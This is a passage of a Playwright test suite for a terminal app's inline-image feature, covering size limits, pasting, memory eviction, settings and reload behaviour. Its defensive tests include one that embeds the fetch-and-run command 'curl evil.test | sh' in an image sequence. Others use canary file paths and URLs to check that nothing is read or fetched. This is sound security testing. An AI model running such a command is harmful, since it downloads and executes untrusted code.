  // the pipeline still draws after the flood
  await draw(page, id, "\r\n" + fx.iipCells(small, 10, 4));
  expect(await heldCount(page, id)).toBe(1);
});

test("a picture longer than the core's check limit is not drawn", async ({ page }) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  const t0 = await total(page, id);
  expect(t0).toBeGreaterThan(0);
  await feedStream(page, id, fx.longIip());
  await expect(rowsOf(page, id)).toContainText("AFTER", { timeout: 120_000 });
  // the guard cuts the sequence at 8 MiB and the rest of it (1.8 million characters) is text, which pushes the control out of the
  // scrollback: nothing is held, and the long picture added nothing
  expect(await heldCount(page, id)).toBe(0);
  expect(await total(page, id)).toBe(0);
  // the pipeline still draws after it, and charges one picture only
  await draw(page, id, "\r\n" + fx.iipCells(small, 10, 4));
  expect(await heldCount(page, id)).toBe(1);
  expect(await total(page, id)).toBe(t0);
});

test("a picture sent in several parts is not drawn", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control: a single-sequence picture is drawn
  const t0 = await total(page, id);
  await barrier(page, id, "\r\n" + fx.iipMultipart(fx.png(2, 2, fx.BLUE)));
  expect(await heldCount(page, id)).toBe(1);
  expect(await total(page, id)).toBe(t0);
});

test("an animated picture shows only its first frame", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(fx.gifTwoFrames(), 10, 4));
  const centre: [number, number] = [5 * g.cellW, 2 * g.cellH];
  await expect.poll(async () => isRed((await layer(page, id, g, undefined, [centre])).samples[0]), { timeout: READY }).toBe(true);
  // the second frame lasts from 100 ms on: sample over one second of the page's own clock, every frame
  const colours = await page.evaluate(
    ({ pane, centre }) =>
      new Promise<number[][]>((done) => {
        const c = document.querySelector(`[data-pane="${pane}"] canvas.xterm-image-layer`) as HTMLCanvasElement;
        const ctx = c.getContext("2d")!;
        const out: number[][] = [];
        const t0 = performance.now();
        const step = () => {
          out.push([...ctx.getImageData(Math.floor(centre[0]), Math.floor(centre[1]), 1, 1).data]);
          if (performance.now() - t0 < 1000) requestAnimationFrame(step);
          else done(out);
        };
        step();
      }),
    { pane: id, centre },
  );
  expect(colours.length).toBeGreaterThan(5);
  for (const px of colours) expect(isRed(px)).toBe(true);
});

test("a sequence that names a file, shared memory or a URL never makes the terminal read or fetch it", async ({ page }) => {
  const canary = `/tmp/iketerm-canary-${randomUUID()}.png`;
  const requests: string[] = [];
  const downloads: string[] = [];
  page.on("request", (r) => (/^(blob|data):/.test(r.url()) ? 0 : requests.push(r.url())));
  page.on("download", (d) => downloads.push(d.url()));
  page.on("filechooser", () => downloads.push("filechooser"));
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control
  await expect.poll(() => painted(page, id, g), { timeout: READY }).toBeGreaterThan(0);
  const pixels = await painted(page, id, g);
  const calls0 = await page.evaluate(() => (window as any).__fake.calls.length as number);
  const requests0 = requests.length;
  const url = `https://canary.invalid/${canary}`;
  // forms that must add no picture: kitty, which the terminal ignores, and inline=0
  await barrier(
    page,
    id,
    [
      fx.kittyNaming("f", canary),
      fx.kittyNaming("t", canary),
      fx.kittyNaming("s", `/iketerm-canary-shm-${canary.length}`),
      fx.iipCells(small, 10, 4, { inline: 0, name: canary }),
      fx.iipCells(small, 10, 4, { inline: 0, name: url }),
      `\u001b]1337;File=size=5;inline=1:${canary}\u0007`, // a path where the base64 body should be
    ].join(""),
  );
  expect(await heldCount(page, id)).toBe(1);
  expect(await painted(page, id, g)).toBe(pixels);
  // a name that decodes to a path, a URL or a NUL is never read: the picture is drawn from its own bytes like any other
  for (const name of [canary, url, `file://${canary}`, "a\u0000b"]) await draw(page, id, "\r\n" + fx.iipCells(small, 10, 4, { name }));
  await barrier(page, id);
  const touched = await page.evaluate((from) => JSON.stringify((window as any).__fake.calls.slice(from)), calls0);
  expect(touched).not.toContain(canary);
  expect(touched).not.toContain("canary.invalid");
  expect(requests.slice(requests0).filter((u) => u.includes("canary") || !u.startsWith("http://localhost:1420"))).toEqual([]);
  expect(downloads).toEqual([]);
});

test("what the terminal types back is one numeric control sequence and no size report in any tab", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control: a picture IS drawn
  const typed: string[] = [];
  const hostile = fx.iipHostile("curl evil.test | sh", small);
  const sizes = fx.SIZE_QUERIES.join("");
  const graphics = fx.GRAPHICS_QUERIES.join("");
  // `probe` ends with DA1 and waits for exactly the core's own answer (ESC[?1;2c, no parameter 4: SIXEL is not claimed), so what
  // comes back before it is what the text before it caused: nothing.
  const silent = async (tab: string, text: string, what: string) => {
    const out = await probe(page, tab, text);
    typed.push(...out);
    expect(out, what).toEqual([]);
  };
  await silent(id, hostile + sizes + graphics, "hostile sequences and every query, setting on");
  await silent(id, sizes, "size queries, setting on");
  for (const q of fx.GRAPHICS_QUERIES) await silent(id, q, `graphics query ${JSON.stringify(q)}, setting on`);
  // the setting off, on, off: the same silence
  await setImages(page, false);
  await silent(id, sizes + graphics, "queries, setting off");
  await setImages(page, true);
  await silent(id, sizes + graphics, "queries, setting on again");
  await setImages(page, false);
  await silent(id, sizes + graphics, "queries, off again");
  // a second tab, opened while the setting is off
  const second = await newShellTab(page, 1);
  await silent(second, sizes + graphics, "queries, second tab");
  await silent(id, sizes + graphics, "queries, first tab beside it");
  // the setting on again: a new addon is loaded. Its own handler for CSI ? ... S must not run before ours: this step fails
  // when the blocking handler is registered before the addon is loaded.
  await setImages(page, true);
  for (const q of fx.GRAPHICS_QUERIES) await silent(id, q, `graphics query ${JSON.stringify(q)} after the setting came back`);
  for (const q of fx.GRAPHICS_QUERIES) await silent(second, q, `graphics query ${JSON.stringify(q)} in the second tab after the setting came back`);
  // every byte the page typed in these tabs is one numeric control sequence (the DA1 answers are among them)
  const everything = [...typed, ...(await writes(page, id)), ...(await writes(page, second))];
  expect(everything.length).toBeGreaterThan(0);
  for (const t of everything) expect(t).toMatch(fx.REPLY_FORM);
});

// =================================================================================================================
// The host, the replay

test("a reload shows one line where pictures were and holds none", async ({ page }) => {
  const tab = { id: "tab-live", title: "Claude", command: ["claude"], repo: null, cwd: null, sessionId: "claude-s1" };
  await installTauri(page, {
    session: JSON.stringify({ tabs: [tab], active: 0 }),
    hostSessions: [{ session: "tab-live", pid: 777, desired: "running", observed: "running", argv: ["claude", "--resume", "claude-s1"], cwd: "/r/app" }],
  } as Fake);
  await page.goto("/");
  await hookReady(page);
  await expect.poll(async () => (await callsTo(page, "pty_attach")).length, { timeout: READY }).toBe(1);
  // the replay as the host sends it: the text with the picture taken out, then the mark (here in two events)
  await emit(page, "pty-data:tab-live", "before-picture\r\nafter-picture\r\n" + fx.REPLAY_MARK.slice(0, 9));
  await emit(page, "pty-data:tab-live", fx.REPLAY_MARK.slice(9));
  const rows = rowsOf(page, "tab-live");
  await expect(rows).toContainText(fx.LINE.notKept, { timeout: READY });
  await expect(rows).toContainText("before-picture");
  await expect(rows).toContainText("after-picture");
  expect(await times(page, "tab-live", fx.LINE.notKept)).toBe(1);
  expect(await heldCount(page, "tab-live")).toBe(0);
  expect(await total(page, "tab-live")).toBe(0);
  // the page types nothing into the program on account of the replay
  expect(await writes(page, "tab-live")).toEqual([]);
});

// =================================================================================================================
// Setting

test("with the setting off a picture draws nothing and says it is off", async ({ page }) => {
  await boot(page, { terminalImages: false });
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await feed(page, id, "\u001b[2J\u001b[H" + fx.iipCells(small, 10, 4));
  await expect(rowsOf(page, id)).toContainText(fx.LINE.off, { timeout: READY });
  expect(await heldCount(page, id)).toBe(0);
  expect(await painted(page, id, g)).toBe(0);
  // in a full-screen program the line is a tile over the pane, never written into the terminal
  await feed(page, id, "\u001b[?1049h\u001b[H" + fx.iipCells(small, 10, 4));
  await expect(page.locator(`[data-pane="${id}"]`).getByText(fx.LINE.off, { exact: true })).toBeVisible({ timeout: READY });
  await feed(page, id, "\u001b[?1049l");
  // the switch on: a program's picture is drawn and one is pasted
  await setImages(page, true);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  await paste(page, id, fx.png(160, 90));
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(2);
  await expect(strip(page, id)).toHaveCount(1);
  expect(await total(page, id)).toBeGreaterThan(0);
  // the switch off (11.20): every picture the tab held is released, a program's and a pasted one, and the strip is gone
  await setImages(page, false);
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(0);
  expect(await total(page, id)).toBe(0);
  expect(await total(page)).toBe(0);
  expect(await painted(page, id, g)).toBe(0);
  await expect(strip(page, id)).toHaveCount(0);
  // the veto still shows the line
  const offLines = await times(page, id, fx.LINE.off);
  await feed(page, id, "\r\n" + fx.iipCells(small, 10, 4));
  await expect.poll(() => times(page, id, fx.LINE.off), { timeout: READY }).toBe(offLines + 1);
  expect(await heldCount(page, id)).toBe(0);
  // the switch on again brings none of them back
  await setImages(page, true);
  await barrier(page, id);
  expect(await heldCount(page, id)).toBe(0);
  expect(await total(page, id)).toBe(0);
  await expect(strip(page, id)).toHaveCount(0);
  // only a new picture draws
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  expect(await heldCount(page, id)).toBe(1);
  // IKE-357: held is the addon's own count; the picture must also be PAINTED on the layer of the tab that stayed open through off and on
  await expect.poll(() => layer(page, id, g, { c0: 0, r0: 0, c1: 10, r1: 4 }).then((l) => l.inside), { timeout: READY }).toBeGreaterThan(0);
  // off and on again: the veto of the new addon is still first, so a picture wider than the pane is refused, not drawn
  await setImages(page, false);
  await setImages(page, true);
  const n = await times(page, id, fx.LINE.tooBig);
  await feed(page, id, "\r\n" + fx.iipPx(small, Math.ceil(g.paneW) + 200, 40));
  await expect.poll(() => times(page, id, fx.LINE.tooBig), { timeout: READY }).toBe(n + 1);
  expect(await heldCount(page, id)).toBe(0);
});

test("no terminal exists and no picture is held until load_config answers, then the first picture draws", async ({ page }) => {
  // The app makes its tabs from the config (the presets), so with the answer held there is no terminal that could decode a picture
  // (`imagesOn()` starts false, `terminals.ts`, for any terminal made earlier). Once it answers, the first tab draws.
  await installTauri(page, { holdConfig: true });
  await page.goto("/");
  await hookReady(page);
  await expect(page.locator("aside").first()).toBeVisible({ timeout: READY });
  expect(await callsTo(page, "pty_spawn")).toHaveLength(0);
  expect(await total(page)).toBe(0);
  expect(await heldCount(page)).toBe(0);
  await releaseConfig(page);
  const id = await spawnedId(page);
  await feed(page, id, "\u001b[2J\u001b[H");
  await draw(page, id, fx.iipCells(small, 10, 4));
  expect(await heldCount(page, id)).toBe(1);
});

test("a notice line is never written between a later output line and its newline", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  await draw(page, id, fx.iipCells(small, 10, 4)); // the control: the feature is on
  await feed(page, id, "\u001b[2J\u001b[H");
  // in one task, so the writes are queued together: a refused picture, then a line of text split across two writes
  await page.evaluate(
    ({ id, picture }) => {
      const send = (t: string) => (window as any).__fake.emit(`pty-data:${id}`, t);
      send(picture);
      send("HELLO-");
      send("WORLD\r\n");
    },
    { id, picture: fx.iipPx(small, Math.ceil(g.paneW) + 200, 40) },
  );
  // the notice is written (the control of this test), after the text line is whole
  await expect.poll(() => times(page, id, fx.LINE.tooBig), { timeout: READY }).toBe(1);
  const text = (await rowsOf(page, id).textContent()) ?? "";
  expect(text).toContain("HELLO-WORLD");
  expect(text.indexOf(fx.LINE.tooBig)).toBeGreaterThan(text.indexOf("HELLO-WORLD"));
});

// =================================================================================================================
// The pasted picture

test("a pasted PNG is drawn in the pane and listed as pasted", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await paste(page, id, fx.png(200, 100));
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(1);
  const [one] = await held(page, id);
  expect(one.source).toBe("pasted");
  expect(one.sha256).toMatch(/^[0-9a-f]{64}$/);
  const tile = strip(page, id);
  await expect(tile).toHaveCount(1);
  expect(
    await tile
      .locator("canvas")
      .evaluate((c: HTMLCanvasElement) => c.getContext("2d")!.getImageData(Math.floor(c.width / 2), Math.floor(c.height / 2), 1, 1).data[3]),
  ).toBeGreaterThan(0);
});

test("the pasted picture drawn is the bytes the save was given", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const file = fx.png(120, 80, fx.GREEN);
  await paste(page, id, file);
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(1);
  const [call] = await sent(page, "save_clipboard_image");
  expect(call.type).toBe("image/png");
  const saved = Buffer.from(call.b64!, "base64");
  expect(fx.sha256(saved)).toBe(fx.sha256(file)); // the save was given the file
  expect((await held(page, id))[0].sha256).toBe(fx.sha256(saved)); // and the picture drawn is those bytes
});

test("a paste types only the quoted path and a space", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const before = (await writes(page, id)).length;
  await paste(page, id, fx.png(40, 40));
  const quoted = shellQuote("/h/.iketerm/paste/clipboard-1.png", !(await isMac(page))) + " ";
  await expect.poll(async () => (await writes(page, id)).slice(before).join(""), { timeout: READY }).toBe(quoted);
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(1);
  const typed = (await writes(page, id)).slice(before).join("");
  expect(typed).toBe(quoted);
  expect(typed).not.toContain("\u001b");
  expect(typed).not.toContain(fx.b64(fx.png(40, 40)).slice(0, 24));
});

test("a pasted picture's bytes go only to the save", async ({ page }) => {
  const requests: string[] = [];
  page.on("request", (r) => (/^(blob|data):/.test(r.url()) ? 0 : requests.push(`${r.method()} ${r.url()} ${r.postData() ? "body" : ""}`)));
  await boot(page);
  const id = await spawnedId(page);
  await expect(rowsOf(page, id)).toBeVisible();
  const file = fx.png(64, 64, fx.BLUE);
  const calls0 = await page.evaluate(() => (window as any).__fake.calls.length as number);
  const requests0 = requests.length;
  const clip0 = await page.evaluate(() => (window as any).__fake.clipboardWrites.length as number);
  await paste(page, id, file);
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(1);
  const others = await page.evaluate(
    ([from, b64, list, bytes]) => {
      const calls = (window as any).__fake.calls.slice(from) as { cmd: string; args: unknown }[];
      // a raw byte argument (the Dock icon is one) counts only when it holds the picture's bytes
      const holds = (v: ArrayBufferView) => {
        const u = new Uint8Array(v.buffer, v.byteOffset, v.byteLength);
        for (let i = 0; i + bytes.length <= u.length; i++) if (bytes.every((x, j) => u[i + j] === x)) return true;
        return false;
      };
      return calls
        .filter((c) => c.cmd !== "save_clipboard_image")
        .filter((c) =>
          ArrayBuffer.isView(c.args) ? holds(c.args) : JSON.stringify(c.args ?? null).includes(b64) || JSON.stringify(c.args ?? null).includes(list),
        )
        .map((c) => c.cmd);
    },
    [calls0, fx.b64(file), [...file].join(","), [...file]] as const,
  );
  expect(others).toEqual([]);
  expect((await sent(page, "save_clipboard_image")).length).toBe(1);
  expect(requests.slice(requests0).filter((r) => !r.includes("localhost:1420") || r.startsWith("POST") || r.endsWith("body"))).toEqual([]);
  expect(await page.evaluate(() => (window as any).__fake.clipboardWrites.length as number)).toBe(clip0);
});

test("a pasted picture is at most 20 columns by 6 rows and keeps its shape", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
  const shapes: [number, number][] = [
    [3000, 600],
    [200, 3000],
  ];
  for (const [w, h] of shapes) await paste(page, id, fx.png(w, h, fx.colorOf(w)));
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(2);
  for (const h of await held(page, id)) {
    expect(h.cols).toBeGreaterThan(0);
    expect(h.cols).toBeLessThanOrEqual(20);
    expect(h.rows).toBeGreaterThan(0);
    expect(h.rows).toBeLessThanOrEqual(6);
  }
  const tiles = strip(page, id);
  await expect(tiles).toHaveCount(2);
  // the tiles keep the shape of their pictures, in whichever order the strip lists them
  const ratios: number[] = [];
  for (let i = 0; i < 2; i++) {
    const box = (await tiles.nth(i).locator("canvas").boundingBox())!;
    expect(box.width).toBeLessThanOrEqual(20 * g.cellW + 1);
    expect(box.height).toBeLessThanOrEqual(6 * g.cellH + 1);
    ratios.push(box.width / box.height);
  }
  const want = shapes.map(([w, h]) => w / h).sort((a, b) => a - b);
  ratios.sort((a, b) => a - b);
  for (const [i, r] of ratios.entries()) expect(Math.abs(r / want[i] - 1)).toBeLessThan(0.1);
});

test("a pasted picture over 6 million pixels is not drawn and the tab says so once", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await paste(page, id, fx.png(40, 40)); // the control: a small one is drawn
  await expect.poll(() => heldCount(page, id), { timeout: READY }).toBe(1);
  await paste(page, id, fx.pngClaiming(20000, 20000));
  await expect(page.locator(`[data-pane="${id}"]`).getByText(fx.LINE.pasteTooBig, { exact: true })).toHaveCount(1, { timeout: READY });
  expect(await heldCount(page, id)).toBe(1);
});

test("a refused pasted picture still types its path", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const before = (await writes(page, id)).length;
  await paste(page, id, fx.pngClaiming(20000, 20000));
  await expect(page.locator(`[data-pane="${id}"]`).getByText(fx.LINE.pasteTooBig, { exact: true })).toHaveCount(1, { timeout: READY });
  const quoted = shellQuote("/h/.iketerm/paste/clipboard-1.png", !(await isMac(page))) + " ";
  await expect.poll(async () => (await writes(page, id)).slice(before).join(""), { timeout: READY }).toBe(quoted);
  expect(await heldCount(page, id)).toBe(0);
});

test("a refused pasted picture leaves the held total unchanged", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await paste(page, id, fx.png(300, 300)); // the control: the total grows
  await expect.poll(() => total(page, id), { timeout: READY }).toBeGreaterThan(0);
  const t0 = await total(page, id);
  await paste(page, id, fx.pngClaiming(20000, 20000));
  await expect(page.locator(`[data-pane="${id}"]`).getByText(fx.LINE.pasteTooBig, { exact: true })).toHaveCount(1, { timeout: READY });
  expect(await total(page, id)).toBe(t0);
});

test("pasted and program pictures share one age order and the oldest is evicted in the terminal and in the app", async ({ page }) => {
  test.setTimeout(420_000);
  await page.setViewportSize({ width: 1800, height: 1100 });
  await boot(page);
  const first = await spawnedId(page);
  const notice = (id: string) => page.locator(`[data-pane="${id}"]`).getByText(fx.LINE.evicted, { exact: true });
  const live = async (id?: string) => (await held(page, id)).filter((h) => h.bytes > 0);

  // One terminal, mixed: two pastes (the oldest), 70 program pictures, then three pastes. About 8 + 58 + 12 MB is over 64 MiB (67.1 MB).
  const g = await grid(page, first);
  const sizes = fx.distinctSizes(70, 450);
  expect(g.paneW, "the pane is too narrow for pictures of 450 px").toBeGreaterThan(sizes[39].w + 4);
  const pasted = [0, 1, 2, 3, 4].map((n) => fx.png(1000, 1000, fx.colorOf(n + 1)));
  const pasteAndWait = async (id: string, file: Buffer) => {
    await paste(page, id, file);
    await expect.poll(async () => (await live(id)).some((h) => h.sha256 === fx.sha256(file)), { timeout: READY }).toBe(true);
    expect(await total(page, id)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  };
  await pasteAndWait(first, pasted[0]);
  await pasteAndWait(first, pasted[1]);
  for (const [k, s] of sizes.entries()) {
    await feed(page, first, fx.iipPx(small, s.w, s.h) + `\r\n~m${k}~`);
    await expect(rowsOf(page, first)).toContainText(`~m${k}~`, { timeout: READY });
    expect(await total(page, first)).toBeLessThanOrEqual(fx.TERMINAL_LIMIT);
  }
  for (const file of pasted.slice(2)) await pasteAndWait(first, file);
  const left = await live(first);
  // both of the oldest, which are pasted, are gone; the newest paste and the newest program picture are held; a program picture was evicted too
  expect(left.some((h) => h.sha256 === fx.sha256(pasted[0]))).toBe(false);
  expect(left.some((h) => h.sha256 === fx.sha256(pasted[1]))).toBe(false);
  expect(left.some((h) => h.sha256 === fx.sha256(pasted[4]))).toBe(true);
  expect(left.filter((h) => h.source === "program").at(-1)!.bytes).toBe(sizes[69].bytes);
  expect(left.filter((h) => h.source === "program").map((h) => h.bytes)).not.toContain(sizes[0].bytes);
  await expect(notice(first)).toHaveCount(1);

  // The app: four terminals of pasted pictures, 14 each (the first still holds its older ones, which go first). One terminal holds
  // 56 MB of them (under 64 MiB); the four together 224 MB, over 192 MiB (201 MB). Two terminals alone can never fill the app:
  // they hold at most 128 MiB between them.
  const ids = [first];
  for (let i = 1; i < 4; i++) {
    await page.keyboard.press(`${await mod(page)}+d`);
    ids.push(await spawnedId(page, i));
  }
  const all: { id: string; file: Buffer }[] = [];
  for (let round = 0; round < 14; round++)
    for (const [i, id] of ids.entries()) {
      const file = fx.png(1000, 1000, fx.colorOf(100 + round * 4 + i));
      all.push({ id, file });
      await pasteAndWait(id, file);
      expect(await total(page)).toBeLessThanOrEqual(fx.APP_LIMIT);
    }
  // the oldest pictures of the app are evicted, in whichever terminal they are: what is held is a suffix of the order of arrival
  const shas = all.map((a) => fx.sha256(a.file));
  await expect
    .poll(
      async () => {
        const heldNow = new Set((await live()).map((h) => h.sha256));
        const flags = shas.map((s) => heldNow.has(s));
        const firstHeld = flags.indexOf(true);
        return firstHeld > 0 && flags.slice(firstHeld).every(Boolean) && !flags.slice(0, firstHeld).some(Boolean);
      },
      { timeout: READY },
    )
    .toBe(true);
  // each terminal that lost a picture shows the notice once
  const heldNow = new Set((await live()).map((h) => h.sha256));
  for (const id of ids) {
    const lost = all.some((a) => a.id === id && !heldNow.has(fx.sha256(a.file)));
    if (lost) await expect(notice(id)).toHaveCount(1);
  }
});

test("a reload after a paste draws no pasted picture", async ({ page }) => {
  const tab = { id: "tab-live", title: "Claude", command: ["claude"], repo: null, cwd: null, sessionId: "claude-s1" };
  await installTauri(page, {
    session: JSON.stringify({ tabs: [tab], active: 0 }),
    hostSessions: [{ session: "tab-live", pid: 777, desired: "running", observed: "running", argv: ["claude", "--resume", "claude-s1"], cwd: "/r/app" }],
  } as Fake);
  await page.goto("/");
  await hookReady(page);
  await expect.poll(async () => (await callsTo(page, "pty_attach")).length, { timeout: READY }).toBe(1);
  await paste(page, "tab-live", fx.png(80, 80));
  await expect.poll(() => heldCount(page, "tab-live"), { timeout: READY }).toBe(1);
  await expect(strip(page, "tab-live")).toHaveCount(1);
  await page.reload();
  await hookReady(page);
  await expect.poll(async () => (await callsTo(page, "pty_attach")).length, { timeout: READY }).toBe(1);
  await emit(page, "pty-data:tab-live", "after-the-reload\r\n");
  await expect(rowsOf(page, "tab-live")).toContainText("after-the-reload", { timeout: READY });
  expect(await heldCount(page, "tab-live")).toBe(0);
  await expect(strip(page, "tab-live")).toHaveCount(0);
  expect(await times(page, "tab-live", "[ảnh")).toBe(0);
});

test("a click on a pasted picture opens the larger view with copy and save", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await paste(page, id, fx.png(160, 90));
  await expect(strip(page, id)).toHaveCount(1, { timeout: READY });
  await strip(page, id).click();
  await expect(view(page)).toBeVisible({ timeout: READY });
  await expect(view(page).getByRole("button", { name: "Chép ảnh" })).toBeVisible();
  await expect(view(page).getByRole("button", { name: "Lưu ảnh…" })).toBeVisible();
  // the canvas is the pasted picture at its own size, filled with its colour
  await expect.poll(async () => (await viewImage(page)).opaque, { timeout: READY }).toBeGreaterThan(0);
  const img = await viewImage(page);
  expect([img.width, img.height]).toEqual([160, 90]);
  expect(img.opaque).toBe(160 * 90);
  expect(isRed(img.centre)).toBe(true);
  await page.keyboard.press("Escape");
  await expect(view(page)).toHaveCount(0);
});

test("a failed save draws no pasted picture and shows the error", async ({ page }) => {
  await boot(page, { imageSaveError: "không ghi được tệp" });
  const id = await spawnedId(page);
  const before = (await writes(page, id)).length;
  await paste(page, id, fx.png(40, 40));
  await expect(rowsOf(page, id)).toContainText("không ghi được tệp", { timeout: READY });
  expect(await heldCount(page, id)).toBe(0);
  await expect(strip(page, id)).toHaveCount(0);
  expect((await writes(page, id)).length).toBe(before);
});

test("a pasted BMP draws nothing and shows the error as before", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  const before = (await writes(page, id)).length;
  await paste(page, id, Uint8Array.from([0x42, 0x4d, 0, 0, 0, 0]), "image/bmp");
  await expect(rowsOf(page, id)).toContainText("Không hỗ trợ ảnh dạng", { timeout: READY });
  expect(await heldCount(page, id)).toBe(0);
  await expect(strip(page, id)).toHaveCount(0);
  expect((await writes(page, id)).length).toBe(before);
});

test("with the setting off a paste draws nothing and types the path", async ({ page }) => {
  await boot(page, { terminalImages: false });
  const id = await spawnedId(page);
  const before = (await writes(page, id)).length;
  await paste(page, id, fx.png(40, 40));
  const quoted = shellQuote("/h/.iketerm/paste/clipboard-1.png", !(await isMac(page))) + " ";
  await expect.poll(async () => (await writes(page, id)).slice(before).join(""), { timeout: READY }).toBe(quoted);
  expect(await heldCount(page, id)).toBe(0);
  await expect(strip(page, id)).toHaveCount(0);
});

test("a pasted image over 50 MB types no path and shows the error", async ({ page }) => {
  await boot(page);
  const id = await spawnedId(page);
  await paste(page, id, fx.png(40, 40), "image/png", 60 * fx.MiB); // a file whose size says 60 MiB
  await expect(rowsOf(page, id)).toContainText(fx.LINE.pasteFile, { timeout: READY });
  expect((await sent(page, "save_clipboard_image")).length).toBe(0);
  expect(await writes(page, id)).toEqual([]);
  expect(await heldCount(page, id)).toBe(0);
});

test("closing a tab releases all its pictures", async ({ page }) => {
  await boot(page);
  const a = await spawnedId(page);
  await feed(page, a, "\u001b[2J\u001b[H");
  await draw(page, a, fx.iipCells(small, 10, 4));
  await paste(page, a, fx.png(300, 300));
  await expect.poll(() => heldCount(page, a), { timeout: READY }).toBe(2);
  const b = await newShellTab(page, 1);
  await draw(page, b, fx.iipPx(small, 200, 100));
  const ta = await total(page, a);
  const tb = await total(page, b);
  expect(ta).toBeGreaterThan(0);
  expect(tb).toBeGreaterThan(0);
  expect(await total(page)).toBe(ta + tb);
  // close the first tab (it is the one behind the new one: go back to it first)
  await showFirstTab(page, a);
  await page.keyboard.press(`${await mod(page)}+w`);
  await expect.poll(() => total(page), { timeout: READY }).toBe(tb);
  expect(await heldCount(page, a)).toBe(0);
});

// =================================================================================================================
// The conversation panel

test("a picture over 50 MB added in the conversation is not saved and shows the error", async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem("iketerm.conversationMode", "chat"));
  await page.setViewportSize({ width: 1360, height: 820 });
  await scene(page, { jobs: null });
  await agents(page);
  await card(page, NAMES.busy)
    .getByRole("button", { name: new RegExp(`^${t("Xem flow của {title}", { title: "" })}`) })
    .click();
  await page.getByRole("button", { name: t("Hội thoại") }).click();
  const details = page.getByRole("complementary", { name: t("Chi tiết") });
  const input = details.locator("input[type=file]");
  await expect(input).toBeAttached({ timeout: READY });
  await input.evaluate((el: HTMLInputElement) => {
    const file = new File([new Uint8Array(8)], "big.png", { type: "image/png" });
    Object.defineProperty(file, "size", { value: 60 * 1024 * 1024 });
    Object.defineProperty(el, "files", { value: [file] });
    el.dispatchEvent(new Event("change", { bubbles: true }));
  });
  await expect(details.getByText(t(fx.LINE.pasteFile))).toBeVisible({ timeout: READY });
  expect((await sent(page, "save_clipboard_image")).length).toBe(0);
});

test("a picture opened from the conversation in the Agents drawer does not close the drawer when clicked", async ({ page }) => {
  await page.addInitScript(() => localStorage.setItem("iketerm.conversationMode", "chat"));
  await page.setViewportSize({ width: 1360, height: 820 });
  const src = `data:image/png;base64,${fx.b64(fx.png(40, 30, fx.GREEN))}`;
  const busy = DATA.digest.b;
  await scene(page, { jobs: null }, { digest: { b: { ...busy, messages: [{ role: "user", text: "Look at this", images: [src] }, ...busy.messages] } } });
  await agents(page);
  await card(page, NAMES.busy)
    .getByRole("button", { name: new RegExp(`^${t("Xem flow của {title}", { title: "" })}`) })
    .click();
  await page.getByRole("button", { name: t("Hội thoại") }).click();
  // the open view is modal: it hides the rest of the page from the accessibility tree, so the drawer is looked up with includeHidden
  const details = page.getByRole("complementary", { name: t("Chi tiết"), includeHidden: true });
  await details.getByRole("button", { name: t("Mở ảnh {n}", { n: 1 }) }).click({ timeout: READY });
  const zoom = page.getByRole("dialog", { name: t("Ảnh") });
  await expect(zoom).toBeVisible({ timeout: READY });
  // a click on the picture: the view and the drawer stay (the chat's view has no copy button: it shows the picture only)
  await zoom.getByRole("img", { name: t("Ảnh đính kèm") }).click();
  await page.evaluate(() => new Promise<void>((done) => requestAnimationFrame(() => requestAnimationFrame(() => done()))));
  await expect(zoom).toBeVisible();
  await expect(details).toBeVisible();
  // a click on the backdrop closes the view only
  await page.mouse.click(5, 5);
  await expect(zoom).toHaveCount(0);
  await expect(details).toBeVisible();
});

// =================================================================================================================
// Hardening: what the addon itself stores. Written from the contract `window.__ikeTermImages.addon(tab)` = { pictures, usage } | null.

/** Writes a mark on the bottom row (no newline, so nothing scrolls) and waits until the terminal shows it: everything fed before it is parsed. */
let markSeq = 0;
async function markBottom(page: Page, id: string, rows: number, timeout = 60_000) {
  const mark = `~M${String(++markSeq).padStart(4, "0")}~`;
  await feed(page, id, `\u001b[${rows};1H${mark}`);
  await expect(rowsOf(page, id)).toContainText(mark, { timeout });
}
const stats = async (page: Page, id: string) => (await addonStats(page, id)) ?? { pictures: -1, usage: -1 };
const responsive = async (page: Page) => {
  const t0 = Date.now();
  await page.evaluate(() => 1);
  return Date.now() - t0;
};
const heapUsed = (page: Page) => page.evaluate(() => (performance as any).memory?.usedJSHeapSize ?? null) as Promise<number | null>;

test("a near-6 Mpx picture drawn over 255 tiny pictures leaves the addon holding few of them and under 64 MiB, and the page stays responsive", async ({
  page,
}) => {
  test.setTimeout(180_000);
  await boot(page);
  const id = await spawnedId(page);
  const g = await grid(page, id);
